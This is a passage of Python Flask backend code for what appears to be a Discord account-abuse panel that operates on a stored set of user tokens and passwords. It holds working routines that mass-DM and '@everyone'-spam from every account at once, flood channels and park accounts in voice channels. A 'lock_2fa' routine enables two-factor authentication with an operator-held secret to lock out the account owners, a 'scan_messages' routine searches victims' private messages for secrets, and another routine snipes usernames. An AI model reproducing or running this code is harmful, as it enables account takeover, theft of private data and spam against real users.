                guild_ch_count = 0
                dead = False
                # Count DMs
                try:
                    r = _discord_get(tok, '/users/@me/channels')
                    if r.status_code == 200:
                        dms = [c for c in r.json() if c.get('type') in (1, 3)]
                        dm_count = len(dms)
                    elif r.status_code == 401:
                        dead = True
                        return (0, 0, True)
                except Exception:
                    pass
                # Count guild text channels
                try:
                    r2 = _discord_get(tok, '/users/@me/guilds')
                    if r2.status_code == 200:
                        for guild in r2.json():
                            try:
                                rc = _discord_get(tok, f'/guilds/{guild["id"]}/channels')
                                if rc.status_code == 200:
                                    text_chs = [c for c in rc.json() if c.get('type') in (0, 5)]
                                    guild_ch_count += len(text_chs)
                            except Exception:
                                continue
                except Exception:
                    pass
                _log_action(identifier, 'mass_dm', f'  📊 {uname}: {dm_count} DMs, {guild_ch_count} guild channels', 'dim')
                return (dm_count, guild_ch_count, dead)

            with ThreadPoolExecutor(max_workers=min(len(valid), 30)) as scan_pool:
                results = list(scan_pool.map(_prescan_token, valid))

            for dm_c, guild_c, dead in results:
                total_dms += dm_c
                total_guild_channels += guild_c
                if dead:
                    scan_dead += 1

            _log_action(identifier, 'mass_dm', f'═══ PRE-SCAN TOTALS ═══', 'accent')
            _log_action(identifier, 'mass_dm', f'  Tokens scanned: {len(valid)} ({scan_dead} dead)', 'cyan')
            _log_action(identifier, 'mass_dm', f'  Total open DMs: {total_dms}', 'cyan')
            _log_action(identifier, 'mass_dm', f'  Total guild text channels: {total_guild_channels}', 'cyan')
            _log_action(identifier, 'mass_dm', f'  Total messages to send: {total_dms + total_guild_channels}', 'cyan')
            _log_action(identifier, 'mass_dm', f'═══════════════════════', 'accent')

            def _send_with_retry(tok, path, payload, label, max_retries=5):
                """Send a message with 429 retry. Returns: 'ok', 'dead', 'blocked', 'failed'."""
                for attempt in range(max_retries):
                    if stop.is_set():
                        return 'stopped'
                    try:
                        r = _discord_post(tok, path, payload)
                    except Exception:
                        return 'failed'
                    if r.status_code == 200:
                        return 'ok'
                    if r.status_code == 401:
                        return 'dead'
                    if r.status_code == 403:
                        return 'blocked'
                    if r.status_code == 429:
                        try:
                            wait = r.json().get('retry_after', 5)
                        except Exception:
                            wait = 5
                        _inc_action_stat(identifier, 'mass_dm', 'ratelimit')
                        _log_action(identifier, 'mass_dm', f'  ⏳ {label} 429 retry {attempt+1}/{max_retries} ({wait:.1f}s)', 'yellow')
                        time.sleep(wait + 0.3)
                        continue
                    return 'failed'
                return 'failed'  # exhausted retries

            def _dm_token(t):
                if stop.is_set():
                    return
                tok = t.get('token', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                if not tok:
                    return
                _log_action(identifier, 'mass_dm', f'── {uname} ──', 'cyan')

                # Phase 1: DMs
                try:
                    r = _discord_get(tok, '/users/@me/channels')
                    if r.status_code == 200:
                        channels = [c for c in r.json() if c.get('type') in (1, 3)]
                        for ch in channels:
                            if stop.is_set():
                                return
                            result = _send_with_retry(tok, f'/channels/{ch["id"]}/messages',
                                                     {'content': message}, f'DM {ch["id"]}')
                            if result == 'ok':
                                _inc_action_stat(identifier, 'mass_dm', 'dm_sent')
                                _log_action(identifier, 'mass_dm', f'  ✓ DM {ch["id"]}', 'green')
                                time.sleep(0.4)
                            elif result == 'dead':
                                _inc_action_stat(identifier, 'mass_dm', 'dead')
                                _log_action(identifier, 'mass_dm', f'  💀 {uname} dead', 'red')
                                return
                            elif result == 'blocked':
                                _inc_action_stat(identifier, 'mass_dm', 'blocked')
                                # 0 delay — 403 doesn't cost rate limit
                            elif result == 'stopped':
                                return
                            else:
                                _inc_action_stat(identifier, 'mass_dm', 'failed')
                                time.sleep(0.4)
                    elif r.status_code == 401:
                        _inc_action_stat(identifier, 'mass_dm', 'dead')
                        _log_action(identifier, 'mass_dm', f'  💀 {uname} dead', 'red')
                        return
                except Exception:
                    pass

                # Phase 2: Guild channels
                try:
                    r2 = _discord_get(tok, '/users/@me/guilds')
                    if r2.status_code == 200:
                        for guild in r2.json():
                            if stop.is_set():
                                return
                            gid = guild['id']
                            try:
                                rc = _discord_get(tok, f'/guilds/{gid}/channels')
                            except Exception:
                                continue
                            if rc.status_code != 200:
                                continue
                            text_chs = [c for c in rc.json() if c.get('type') in (0, 5)]
                            for ch in text_chs:
                                if stop.is_set():
                                    return
                                result = _send_with_retry(tok, f'/channels/{ch["id"]}/messages',
                                                         {'content': f'@everyone {message}'}, f'#{ch.get("name","?")}')
                                if result == 'ok':
                                    _inc_action_stat(identifier, 'mass_dm', 'guild_sent')
                                    _log_action(identifier, 'mass_dm', f'  ✓ #{ch.get("name","?")}', 'green')
                                    time.sleep(0.4)
                                elif result == 'dead':
                                    _inc_action_stat(identifier, 'mass_dm', 'dead')
                                    _log_action(identifier, 'mass_dm', f'  💀 dead', 'red')
                                    return
                                elif result == 'blocked':
                                    _inc_action_stat(identifier, 'mass_dm', 'blocked')
                                    # 0 delay
                                elif result == 'stopped':
                                    return
                                else:
                                    _inc_action_stat(identifier, 'mass_dm', 'failed')
                                    time.sleep(0.4)
                except Exception:
                    pass

                _inc_action_stat(identifier, 'mass_dm', 'tokens_done')

            # ALL tokens at once — one thread per token
            with ThreadPoolExecutor(max_workers=len(valid)) as pool:
                pool.map(_dm_token, valid)

            stats = _get_action_stats(identifier, 'mass_dm')
            _log_action(identifier, 'mass_dm', f'═══ Done · {stats.get("guild_sent",0)} guild + {stats.get("dm_sent",0)} DMs · {stats.get("blocked",0)} blocked ═══', 'accent')
            _finish_action(identifier, 'mass_dm', gen)

        _action_pool.submit(_mass_dm_worker)
        return jsonify({'ok': True, 'message': f'Mass DM started on {len(valid)} tokens (all parallel)'})

    elif action == 'channel_spam':
        channel_id = data.get('channel_id', '').strip()
        guild_id = data.get('guild_id', '').strip()
        message = data.get('message', '').strip()
        if not channel_id or not message:
            return jsonify({'error': 'Channel ID and message required'})
        valid = _limited(tkns.get('valid', []))
        if not valid:
            return jsonify({'error': 'No valid tokens'})

        try:
            delay = max(0.1, float(data.get('delay', 1.0)))
        except (ValueError, TypeError):
            delay = 1.0
        try:
            count = max(1, int(data.get('count', 10)))
        except (ValueError, TypeError):
            count = 10

        _clear_action_logs(identifier, 'channel_spam')
        _clear_action_stats(identifier, 'channel_spam')
        _reset_stop_flag(identifier, 'channel_spam')
        _set_action_running(identifier, 'channel_spam', True)
        stop = _get_stop_flag(identifier, 'channel_spam')
        gen = _new_action_gen(identifier, 'channel_spam')

        def _spam_worker():
            _log_action(identifier, 'channel_spam', f'Channel spam · {count} msgs/token · {len(valid)} tokens', 'accent')

            # Pre-filter tokens in guild if guild_id given
            eligible = valid
            if guild_id:
                eligible = []
                for t in valid:
                    if stop.is_set():
                        break
                    tok = t.get('token', '')
                    uname = t.get('display_name') or t.get('username') or tok[:12]
                    if tok and _check_guild_membership(tok, guild_id):
                        eligible.append(t)
                        _log_action(identifier, 'channel_spam', f'  ✓ {uname} in guild', 'green')
                    else:
                        _log_action(identifier, 'channel_spam', f'  · {uname} not in guild', 'dim')
                if not eligible:
                    _log_action(identifier, 'channel_spam', 'No tokens in guild', 'red')
                    _finish_action(identifier, 'channel_spam', gen)
                    return

            _log_action(identifier, 'channel_spam', f'═══ {len(eligible)} eligible · sending {count} each ═══', 'accent')
            for t in eligible:
                if stop.is_set():
                    break
                tok = t.get('token', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                _log_action(identifier, 'channel_spam', f'── {uname} ──', 'cyan')
                for n in range(count):
                    if stop.is_set():
                        break
                    try:
                        r = _discord_post(tok, f'/channels/{channel_id}/messages', {'content': message})
                        if r.status_code == 200:
                            _inc_action_stat(identifier, 'channel_spam', 'sent')
                            _log_action(identifier, 'channel_spam', f'  [{n+1}/{count}] ✓', 'green')
                        elif r.status_code == 429:
                            retry = r.json().get('retry_after', 5)
                            _inc_action_stat(identifier, 'channel_spam', 'ratelimit')
                            _log_action(identifier, 'channel_spam', f'  [{n+1}/{count}] ⏳ {retry:.1f}s', 'yellow')
                            time.sleep(retry + 0.5)
                        elif r.status_code == 403:
                            _log_action(identifier, 'channel_spam', f'  No permission', 'red')
                            _inc_action_stat(identifier, 'channel_spam', 'failed')
                            break
                        else:
                            _log_action(identifier, 'channel_spam', f'  [{n+1}/{count}] ✗ {r.status_code}', 'red')
                            _inc_action_stat(identifier, 'channel_spam', 'failed')
                    except Exception as e:
                        _log_action(identifier, 'channel_spam', f'  [{n+1}/{count}] ✗ {e}', 'red')
                        _inc_action_stat(identifier, 'channel_spam', 'failed')
                    time.sleep(delay)

            stats = _get_action_stats(identifier, 'channel_spam')
            _log_action(identifier, 'channel_spam', f'═══ Done · {stats.get("sent",0)} sent ═══', 'accent')
            _finish_action(identifier, 'channel_spam', gen)

        _action_pool.submit(_spam_worker)
        return jsonify({'ok': True, 'message': f'Channel spam started'})

    elif action == 'join_voice':
        guild_id = data.get('guild_id', '').strip()
        channel_id = data.get('channel_id', '').strip()
        if not guild_id:
            return jsonify({'error': 'Guild ID required'})
        all_valid = tkns.get('valid', [])
        valid = _limited(all_valid)
        if not valid:
            return jsonify({'error': 'No valid tokens'})

        _clear_action_logs(identifier, 'join_voice')
        _clear_action_stats(identifier, 'join_voice')
        _reset_stop_flag(identifier, 'join_voice')
        _set_action_running(identifier, 'join_voice', True)
        stop = _get_stop_flag(identifier, 'join_voice')
        gen = _new_action_gen(identifier, 'join_voice')

        def _voice_worker():
            import websocket as ws_lib

            vkey = (str(identifier), 'join_voice')
            with _voice_ws_lock:
                _voice_ws_registry[vkey] = {}

            def _recv_json(ws, deadline=None):
                """Recv frames, skip non-JSON. Uses 2s socket timeout for responsiveness."""
                while True:
                    if stop.is_set():
                        raise TimeoutError("stopped")
                    if deadline and time.time() > deadline:
                        raise TimeoutError("recv deadline")
                    try:
                        ws.settimeout(2.0)
                        raw = ws.recv()
                    except Exception as e:
                        err_s = str(e).lower()
                        if 'timed out' in err_s or 'timeout' in err_s:
                            continue  # socket timeout, re-check stop/deadline
                        raise
                    if not raw:
                        continue
                    try:
                        return json.loads(raw)
                    except (json.JSONDecodeError, ValueError):
                        continue

            # Channel detection — use ALL valid tokens for probing, not just limited
            target_channels = []
            if channel_id:
                target_channels = [channel_id]
                _log_action(identifier, 'join_voice', f'Joining {len(valid)} tokens to channel {channel_id}', 'accent')
            else:
                _log_action(identifier, 'join_voice', f'Auto-detecting voice channels in guild {guild_id}...', 'accent')
                for t in all_valid:
                    if stop.is_set():
                        break
                    tok = t.get('token', '')
                    if not tok:
                        continue
                    uname = t.get('display_name') or t.get('username') or tok[:12]
                    try:
                        for _retry in range(3):
                            r = _discord_get(tok, f'/guilds/{guild_id}/channels')
                            if r.status_code == 429:
                                try:
                                    wait = r.json().get('retry_after', 3)
                                except Exception:
                                    wait = 3
                                _log_action(identifier, 'join_voice', f'  [{uname}] 429, waiting {wait:.1f}s...', 'yellow')
                                time.sleep(wait + 0.5)
                                continue
                            break
                        if r.status_code == 200:
                            chs = r.json()
                            vcs = [c for c in chs if c.get('type') in (2, 13)]
                            if vcs:
                                target_channels = [c['id'] for c in vcs]
                                names = [f"#{c.get('name', c['id'])}" for c in vcs]
                                _log_action(identifier, 'join_voice', f'Found {len(vcs)} voice channels: {", ".join(names)}', 'cyan')
                                break
                            else:
                                _log_action(identifier, 'join_voice', f'  [{uname}] 200 but no voice channels, trying next...', 'dim')
                                time.sleep(0.5)
                                continue
                        elif r.status_code in (401, 403):
                            _log_action(identifier, 'join_voice', f'  [{uname}] {r.status_code}, trying next...', 'dim')
                            time.sleep(0.5)
                            continue
                        else:
                            _log_action(identifier, 'join_voice', f'  [{uname}] {r.status_code}', 'red')
                            time.sleep(0.5)
                            continue
                    except Exception:
                        continue
                if not target_channels:
                    _log_action(identifier, 'join_voice', 'No accessible voice channels found after trying all tokens', 'red')
                    _finish_action(identifier, 'join_voice', gen)
                    return

            assignments = []
            for i, t in enumerate(valid):
                ch = target_channels[i % len(target_channels)]
                assignments.append((t, ch))

            if len(target_channels) > 1:
                for ch_id_t in target_channels:
                    count = sum(1 for _, c in assignments if c == ch_id_t)
                    _log_action(identifier, 'join_voice', f'  {ch_id_t}: {count} tokens', 'dim')

            _log_action(identifier, 'join_voice', f'═══ Connecting {len(valid)} tokens ═══', 'accent')

            def _connect_one(t, idx, vc_id):
                """Connect one token to VC with automatic reconnect on disconnect."""
                tok = t.get('token', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                backoff = 5
                max_backoff = 120
                was_connected = False

                while not stop.is_set():
                    ws = None
                    try:
                        # Evict old connection for this token
                        with _voice_ws_lock:
                            ws_map = _voice_ws_registry.get(vkey, {})
                            old = ws_map.pop(tok, None)
                        if old:
                            try: old.close()
                            except: pass

                        ws = ws_lib.create_connection(
                            'wss://gateway.discord.gg/?v=9&encoding=json',
                            header=[f'User-Agent: {_UA}', 'Origin: https://discord.com'],
                            timeout=30
                        )
                        hello = _recv_json(ws, deadline=time.time() + 15)
                        hb = hello.get('d', {}).get('heartbeat_interval', 41250) / 1000

                        ws.send(json.dumps({'op': 2, 'd': {
                            'token': tok, 'capabilities': 30717,
                            'properties': {
                                'os': 'Windows', 'browser': 'Chrome', 'device': '',
                                'system_locale': 'en-US', 'browser_user_agent': _UA,
                                'browser_version': '136.0.0.0', 'os_version': '10',
                                'release_channel': 'stable', 'client_build_number': 368827
                            },
                            'presence': {'status': 'online', 'since': 0, 'activities': [], 'afk': False},
                            'compress': False
                        }}))

                        # Wait for READY
                        seq = None
                        deadline_r = time.time() + 20
                        ready = False
                        while time.time() < deadline_r and not stop.is_set():
                            d = _recv_json(ws, deadline=deadline_r)
                            if d.get('s') is not None: seq = d['s']
                            if d.get('t') == 'READY':
                                ready = True
                                break
                        if stop.is_set():
                            try: ws.close()
                            except: pass
                            return
                        if not ready:
                            try: ws.close()
                            except: pass
                            if not was_connected:
                                _log_action(identifier, 'join_voice', f'  [{idx}] ✗ {uname} READY timeout, retrying in {backoff}s...', 'red')
                            stop.wait(backoff)
                            backoff = min(backoff * 2, max_backoff)
                            continue

                        # Voice state update (op 4)
                        ws.send(json.dumps({'op': 4, 'd': {
                            'guild_id': guild_id, 'channel_id': vc_id,
                            'self_mute': False, 'self_deaf': False, 'self_video': False
                        }}))

                        # Wait for VOICE_STATE_UPDATE confirming channel_id
                        deadline_v = time.time() + 15
                        joined = False
                        while time.time() < deadline_v and not stop.is_set():
                            d = _recv_json(ws, deadline=deadline_v)
                            if d.get('s') is not None: seq = d['s']
                            if d.get('t') == 'VOICE_STATE_UPDATE':
                                vd = d.get('d', {})
                                if str(vd.get('channel_id')) == str(vc_id):
                                    joined = True
                                    break
                            if d.get('op') in (7, 9):
                                break
                        if stop.is_set():
                            try: ws.close()
                            except: pass
                            return

                        if not joined:
                            try: ws.close()
                            except: pass
                            if not was_connected:
                                _log_action(identifier, 'join_voice', f'  [{idx}] ✗ {uname} VC join not confirmed, retrying in {backoff}s...', 'red')
                            stop.wait(backoff)
                            backoff = min(backoff * 2, max_backoff)
                            continue

                        with _voice_ws_lock:
                            ws_map = _voice_ws_registry.get(vkey, {})
                            ws_map[tok] = ws
                        if not was_connected:
                            _inc_action_stat(identifier, 'join_voice', 'connected')
                            _log_action(identifier, 'join_voice', f'  [{idx}] ✓ {uname} in VC ({vc_id})', 'green')
                        else:
                            _log_action(identifier, 'join_voice', f'  [{idx}] ↻ {uname} reconnected to VC ({vc_id})', 'green')
                        was_connected = True
                        backoff = 5  # reset backoff on successful connect

                        # Heartbeat loop — keep alive until stop or disconnect
                        next_hb = time.time() + hb
                        while not stop.is_set():
                            try:
                                now = time.time()
                                if now >= next_hb:
                                    ws.send(json.dumps({'op': 1, 'd': seq}))
                                    next_hb = now + hb
                                ws.settimeout(min(5.0, max(0.5, next_hb - time.time())))
                                try:
                                    raw = ws.recv()
                                except Exception as recv_err:
                                    err_s = str(recv_err).lower()
                                    if 'timed out' in err_s or 'timeout' in err_s:
                                        continue
                                    raise
                                if not raw:
                                    continue
                                try:
                                    d = json.loads(raw)
                                except (json.JSONDecodeError, ValueError):
                                    continue
                                if d.get('s') is not None: seq = d['s']
                                if d.get('op') == 1:
                                    ws.send(json.dumps({'op': 1, 'd': seq}))
                                    next_hb = time.time() + hb
                                elif d.get('op') in (7, 9):
                                    break  # reconnect requested or invalid session
                            except:
                                break  # connection lost

                        # Disconnected — clean up and reconnect
                        with _voice_ws_lock:
                            ws_map = _voice_ws_registry.get(vkey, {})
                            ws_map.pop(tok, None)
                        try: ws.close()
                        except: pass

                        if not stop.is_set():
                            _log_action(identifier, 'join_voice', f'  [{idx}] ↻ {uname} disconnected, reconnecting in {backoff}s...', 'dim')
                            stop.wait(backoff)

                    except Exception as e:
                        if stop.is_set():
                            try:
                                if ws: ws.close()
                            except: pass
                            return
                        if not was_connected:
                            _inc_action_stat(identifier, 'join_voice', 'failed')
                        _log_action(identifier, 'join_voice', f'  [{idx}] ✗ {uname}: {e}, reconnecting in {backoff}s...', 'red')
                        try:
                            if ws: ws.close()
                        except: pass
                        stop.wait(backoff)
                        backoff = min(backoff * 2, max_backoff)

                # Final cleanup when stop is set
                with _voice_ws_lock:
                    ws_map = _voice_ws_registry.get(vkey, {})
                    ws_map.pop(tok, None)
                _log_action(identifier, 'join_voice', f'  [{idx}] · {uname} stopped', 'dim')

            # Spawn one thread per token with 0.4s stagger (matches data_hub.py)
            threads = []
            for idx, (t, vc_id) in enumerate(assignments):
                if stop.is_set():
                    break
                th = threading.Thread(target=_connect_one, args=(t, idx + 1, vc_id), daemon=True)
                th.start()
                threads.append(th)
                if stop.wait(0.4):
                    break  # stop was set during stagger delay

            # Wait for all threads to finish (they run until stop)
            for th in threads:
                th.join()

            # Clean up registry
            with _voice_ws_lock:
                _voice_ws_registry.pop(vkey, None)

            stats = _get_action_stats(identifier, 'join_voice')
            _log_action(identifier, 'join_voice', f'═══ All disconnected · {stats.get("connected",0)} were connected ═══', 'accent')
            _finish_action(identifier, 'join_voice', gen)

        _action_pool.submit(_voice_worker)
        return jsonify({'ok': True, 'message': f'Joining voice...'})

    elif action == 'lock_2fa':
        valid = [t for t in _limited(tkns.get('valid', [])) if t.get('password') and not t.get('mfa')]
        if not valid:
            return jsonify({'error': 'No eligible tokens (need password, no existing 2FA)'})

        _clear_action_logs(identifier, 'lock_2fa')
        _clear_action_stats(identifier, 'lock_2fa')
        _reset_stop_flag(identifier, 'lock_2fa')
        _set_action_running(identifier, 'lock_2fa', True)
        stop = _get_stop_flag(identifier, 'lock_2fa')
        gen = _new_action_gen(identifier, 'lock_2fa')

        def _lock_worker():
            _log_action(identifier, 'lock_2fa', f'Locking 2FA on {len(valid)} tokens...', 'accent')
            for i, t in enumerate(valid):
                if stop.is_set():
                    _log_action(identifier, 'lock_2fa', '⏹ Stopped', 'yellow')
                    break
                tok = t.get('token', '')
                pw = t.get('password', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                if not tok or not pw:
                    _inc_action_stat(identifier, 'lock_2fa', 'skipped')
                    continue
                try:
                    import pyotp
                    secret = pyotp.random_base32(32)
                    totp = pyotp.TOTP(secret)
                    code = totp.now()
                    r = _discord_post(tok, '/users/@me/mfa/totp/enable', {
                        'password': pw, 'secret': secret, 'code': code
                    })
                    if r.status_code == 200:
                        rd = r.json()
                        new_token = rd.get('token')
                        if new_token:
                            t['token'] = new_token
                        t['mfa'] = True
                        t['totp_secret'] = secret
                        t['backup_codes'] = rd.get('backup_codes', [])
                        _inc_action_stat(identifier, 'lock_2fa', 'locked')
                        _log_action(identifier, 'lock_2fa', f'  [{i+1}] ✓ {uname} locked', 'green')
                    else:
                        _inc_action_stat(identifier, 'lock_2fa', 'failed')
                        _log_action(identifier, 'lock_2fa', f'  [{i+1}] ✗ {uname} {r.status_code}', 'red')
                except Exception as e:
                    _inc_action_stat(identifier, 'lock_2fa', 'failed')
                    _log_action(identifier, 'lock_2fa', f'  [{i+1}] ✗ {uname} {e}', 'red')
                time.sleep(1.5)
            _save_tokens(identifier, tkns)
            stats = _get_action_stats(identifier, 'lock_2fa')
            _log_action(identifier, 'lock_2fa', f'═══ Done · {stats.get("locked",0)} locked ═══', 'accent')
            _finish_action(identifier, 'lock_2fa', gen)

        _action_pool.submit(_lock_worker)
        return jsonify({'ok': True, 'message': f'Locking 2FA on {len(valid)} tokens'})

    elif action == 'scan_messages':
        valid = _limited(tkns.get('valid', []))
        if not valid:
            return jsonify({'error': 'No valid tokens to scan'})

        _clear_action_logs(identifier, 'scan_messages')
        _clear_action_stats(identifier, 'scan_messages')
        _reset_stop_flag(identifier, 'scan_messages')
        _set_action_running(identifier, 'scan_messages', True)
        stop = _get_stop_flag(identifier, 'scan_messages')
        gen = _new_action_gen(identifier, 'scan_messages')

        def _scan_worker():
            _log_action(identifier, 'scan_messages', f'Scanning messages on {len(valid)} tokens...', 'accent')
            for i, t in enumerate(valid):
                if stop.is_set():
                    _log_action(identifier, 'scan_messages', '⏹ Stopped', 'yellow')
                    break
                tok = t.get('token', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]
                if not tok:
                    continue
                _log_action(identifier, 'scan_messages', f'── {uname} ──', 'cyan')
                token_finds = 0
                try:
                    # Scan DMs
                    try:
                        r = _discord_get(tok, '/users/@me/channels')
                        if r.status_code == 200:
                            for ch in r.json()[:50]:
                                if stop.is_set():
                                    break
                                ch_id = ch.get('id')
                                if not ch_id:
                                    continue
                                try:
                                    mr = _discord_get(tok, f'/channels/{ch_id}/messages?limit=100')
                                    if mr.status_code == 200:
                                        for msg in mr.json():
                                            content = msg.get('content', '')
                                            for embed in msg.get('embeds', []):
                                                content += '\n' + embed.get('description', '')
                                            finds = _scan_text_for_secrets(content, f'DM {ch_id} user={uname}')
                                            for ftype, fcontent in finds:
                                                if _add_finding(identifier, ftype, fcontent, f'DM {ch_id} user={uname}'):
                                                    token_finds += 1
                                                    _inc_action_stat(identifier, 'scan_messages', 'found')
                                                    _log_action(identifier, 'scan_messages', f'  🔑 {ftype}: {fcontent[:40]}...', 'green')
                                except Exception:
                                    pass
                                time.sleep(0.3)
                    except Exception:
                        pass
                    # Scan guilds
                    try:
                        r = _discord_get(tok, '/users/@me/guilds?limit=100')
                        if r.status_code == 200:
                            for guild in r.json()[:20]:
                                if stop.is_set():
                                    break
                                gid = guild.get('id')
                                try:
                                    cr = _discord_get(tok, f'/guilds/{gid}/channels')
                                    if cr.status_code != 200:
                                        continue
                                    for ch in [c for c in cr.json() if c.get('type') == 0][:10]:
                                        if stop.is_set():
                                            break
                                        try:
                                            mr = _discord_get(tok, f'/channels/{ch["id"]}/messages?limit=50')
                                            if mr.status_code == 200:
                                                for msg in mr.json():
                                                    content = msg.get('content', '')
                                                    for embed in msg.get('embeds', []):
                                                        content += '\n' + embed.get('description', '')
                                                    finds = _scan_text_for_secrets(content, f'Guild {gid} #{ch.get("name","?")} user={uname}')
                                                    for ftype, fcontent in finds:
                                                        if _add_finding(identifier, ftype, fcontent, f'Guild {gid} #{ch.get("name","?")} user={uname}'):
                                                            token_finds += 1
                                                            _inc_action_stat(identifier, 'scan_messages', 'found')
                                                            _log_action(identifier, 'scan_messages', f'  🔑 {ftype}: {fcontent[:40]}...', 'green')
                                        except Exception:
                                            pass
                                        time.sleep(0.3)
                                except Exception:
                                    pass
                    except Exception:
                        pass
                except Exception:
                    _inc_action_stat(identifier, 'scan_messages', 'errors')
                _inc_action_stat(identifier, 'scan_messages', 'scanned')
                if token_finds:
                    _log_action(identifier, 'scan_messages', f'  Found {token_finds} secrets for {uname}', 'green')
                else:
                    _log_action(identifier, 'scan_messages', f'  No secrets found', 'dim')

            stats = _get_action_stats(identifier, 'scan_messages')
            _log_action(identifier, 'scan_messages', f'═══ Done · {stats.get("scanned",0)} scanned, {stats.get("found",0)} findings ═══', 'accent')
            _finish_action(identifier, 'scan_messages', gen)

        _action_pool.submit(_scan_worker)
        return jsonify({'ok': True, 'message': f'Scanning {len(valid)} tokens...'})

    elif action == 'og_username':
        # Get all valid tokens that have a password
        valid = [t for t in tkns.get('valid', []) if t.get('password') and t.get('token')]
        if not valid:
            return jsonify({'error': 'No valid tokens with passwords'})
        if not _OG_WORDS:
            return jsonify({'error': 'Word list not loaded (og_words.txt missing)'})

        if _is_action_running(identifier, 'og_username'):
            return jsonify({'error': 'OG scanner already running'})

        _clear_action_logs(identifier, 'og_username')
        _clear_action_stats(identifier, 'og_username')
        _reset_stop_flag(identifier, 'og_username')
        _set_action_running(identifier, 'og_username', True)
        stop = _get_stop_flag(identifier, 'og_username')
        gen = _new_action_gen(identifier, 'og_username')

        import random as _og_random

        def _og_worker():
            _log_action(identifier, 'og_username', f'OG Username Scanner started', 'accent')
            _log_action(identifier, 'og_username', f'  {len(valid)} tokens with passwords · {len(_OG_WORDS)} words loaded', 'cyan')
            _set_action_stat(identifier, 'og_username', 'tokens', len(valid))

            claimed_tokens = set()  # tokens that successfully claimed a username

            def _try_token(t):
                """Worker for one token — cycles through word list continuously."""
                tok = t.get('token', '')
                pw = t.get('password', '')
                uname = t.get('display_name') or t.get('username') or tok[:12]

                # Get or create tried set for this token
                tried_key = (str(identifier), tok)
                with _og_tried_lock:
                    if tried_key not in _og_tried:
                        _og_tried[tried_key] = set()
                    tried = _og_tried[tried_key]

                _log_action(identifier, 'og_username', f'── {uname} · starting scan ──', 'cyan')

                # Create shuffled word list for this token
                words = list(_OG_WORDS)
                _og_random.shuffle(words)

                cycle = 0
                while not stop.is_set():
                    cycle += 1
                    tried_this_cycle = 0

                    for word in words:
                        if stop.is_set():
                            return

                        # Skip already tried words
                        with _og_tried_lock:
                            if word in tried:
                                continue
                            tried.add(word)

                        tried_this_cycle += 1
                        _inc_action_stat(identifier, 'og_username', 'tried')

                        # Attempt username change via PATCH /users/@me
                        try:
                            r = _discord_patch(tok, '/users/@me', {
                                'username': word,
                                'password': pw
                            })

                            if r.status_code == 200:
                                # SUCCESS — username claimed!
                                _inc_action_stat(identifier, 'og_username', 'claimed')
                                _log_action(identifier, 'og_username', f'  ★ {uname} → "{word}" CLAIMED!', 'green')
                                claimed_tokens.add(tok)
                                # Update token info
                                t['username'] = word
                                try:
                                    rd = r.json()
                                    if rd.get('username'):
                                        t['username'] = rd['username']
                                except Exception:
                                    pass
                                return  # this token is done

                            elif r.status_code == 400:
                                # Username taken or invalid
                                try:
                                    err = r.json()
                                    errs = err.get('username', err.get('errors', {}).get('username', {}).get('_errors', []))
                                    if isinstance(errs, list) and errs:
                                        msg = errs[0] if isinstance(errs[0], str) else errs[0].get('message', '')
                                    else:
                                        msg = str(errs)[:60]
                                except Exception:
                                    msg = 'taken/invalid'

                                # Check if it's a password error
                                pw_errs = ''
                                try:
                                    err_data = r.json()
                                    pw_errs = str(err_data.get('password', err_data.get('errors', {}).get('password', '')))
                                except Exception:
                                    pass
                                if 'password' in pw_errs.lower() and pw_errs:
                                    _log_action(identifier, 'og_username', f'  ✗ {uname} — wrong password, skipping token', 'red')
                                    return

                                # Normal: username taken
                                if tried_this_cycle % 50 == 0:
                                    _log_action(identifier, 'og_username', f'  · {uname} tried {tried_this_cycle} words (last: {word})', 'dim')

                            elif r.status_code == 401:
                                _log_action(identifier, 'og_username', f'  💀 {uname} — token dead', 'red')
                                return

                            elif r.status_code == 429:
                                _inc_action_stat(identifier, 'og_username', 'ratelimit')
                                try:
                                    wait = r.json().get('retry_after', 30)
                                except Exception:
                                    wait = 30
                                _log_action(identifier, 'og_username', f'  ⏳ {uname} rate limited — waiting {wait:.0f}s', 'yellow')
                                # Remove word from tried so it gets retried
                                with _og_tried_lock:
                                    tried.discard(word)
                                    _inc_action_stat(identifier, 'og_username', 'tried', -1)
                                stop.wait(min(wait + 1, 120))
                                continue

                            else:
                                _log_action(identifier, 'og_username', f'  ? {uname} — {r.status_code} on "{word}"', 'yellow')

                        except Exception as e:
                            _log_action(identifier, 'og_username', f'  ✗ {uname} error: {e}', 'red')
                            stop.wait(5)
                            continue

                        # Delay between attempts (avoid hammering)
                        stop.wait(3)

                    # Finished one full cycle through word list
                    if not stop.is_set():
                        _log_action(identifier, 'og_username', f'  ↻ {uname} completed cycle {cycle}, {tried_this_cycle} words tried. Resetting for next cycle...', 'cyan')
                        # Clear tried set for next cycle (words may have freed up)
                        with _og_tried_lock:
                            _og_tried[tried_key] = set()
                            tried = _og_tried[tried_key]
                        # Longer delay between cycles
                        stop.wait(30)

            # Run all token workers in parallel
            with ThreadPoolExecutor(max_workers=min(len(valid), 6)) as pool:
                pool.map(_try_token, valid)

            # Save any username changes
            tkns_fresh = _load_tokens(identifier)
            if claimed_tokens:
                for t in tkns_fresh.get('valid', []):
                    matching = [v for v in valid if v.get('token') == t.get('token')]
                    if matching and matching[0].get('token') in claimed_tokens:
                        t['username'] = matching[0].get('username', t.get('username'))
                _save_tokens(identifier, tkns_fresh)

            stats = _get_action_stats(identifier, 'og_username')
            _log_action(identifier, 'og_username',
                f'═══ Done · {stats.get("tried",0)} words tried · {stats.get("claimed",0)} claimed ═══', 'accent')
            _finish_action(identifier, 'og_username', gen)

        _action_pool.submit(_og_worker)
        return jsonify({'ok': True, 'message': f'OG scanner started on {len(valid)} tokens'})

    elif action == 'status':
        st = _get_status(identifier)
        if not st:
            return jsonify({'ok': True})
        return jsonify({'ok': True, **st})

    return jsonify({'error': 'unknown action'}), 400


# ━━━━━━━━━━━━ API Endpoints (for RESTORECORD) ━━━━━━━━━━━━

@app.route('/api/<identifier>/servers/<int:server_int>/info', methods=['GET'])
@api_key_required
def api_get_server_info(identifier, server_int):
    """RESTORECORD calls this to get server info (guild name, etc). Bot token is NEVER exposed."""
    for s in _load_servers(identifier):
        if int(s['server_int']) == server_int:
            icon = s.get('guild_icon', '')
            # Backfill: if icon is missing, fetch from Discord and store it
            if not icon and s.get('bot_token') and s.get('guild_id'):
